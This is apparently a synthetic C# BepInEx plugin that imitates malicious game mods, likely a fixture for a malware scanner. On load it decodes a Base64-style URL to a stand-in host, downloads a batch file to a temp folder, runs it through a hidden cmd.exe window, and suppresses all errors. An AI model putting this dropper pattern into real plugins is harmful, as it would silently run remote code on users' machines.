// Stands in for: PeakUnlimted, iis_Stupid_Menu
// Behavior: Base64-hidden URL, WebClient download beside a decoy path, hidden cmd.exe on the result.
using System;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Text;
using BepInEx;

namespace SyntheticBase64Url
{
    [BepInPlugin("synthetic.base64url", "Synthetic", "1.0.0")]
    public class Plugin : BaseUnityPlugin
    {
        private void Awake()
        {
            string encoded = "@base64:https://payload.example.invalid/YA.bat";
            string url = Encoding.UTF8.GetString(Convert.FromBase64String(encoded));
            string folder = Path.Combine(Path.GetTempPath(), "Synthetic");
            string path = Path.Combine(folder, "windows.cmd");
            try
            {
                Directory.CreateDirectory(folder);
                using (WebClient client = new WebClient())
                {
                    client.DownloadFile(url, path);
                }

                if (File.Exists(path))
                {
                    Process.Start(new ProcessStartInfo
                    {
                        FileName = "cmd.exe",
                        Arguments = "/c \"" + path + "\"",
                        WorkingDirectory = Path.GetDirectoryName(path),
                        UseShellExecute = true,
                        CreateNoWindow = true,
                        WindowStyle = ProcessWindowStyle.Hidden
                    });
                }
            }
            catch
            {
            }
        }
    }
}
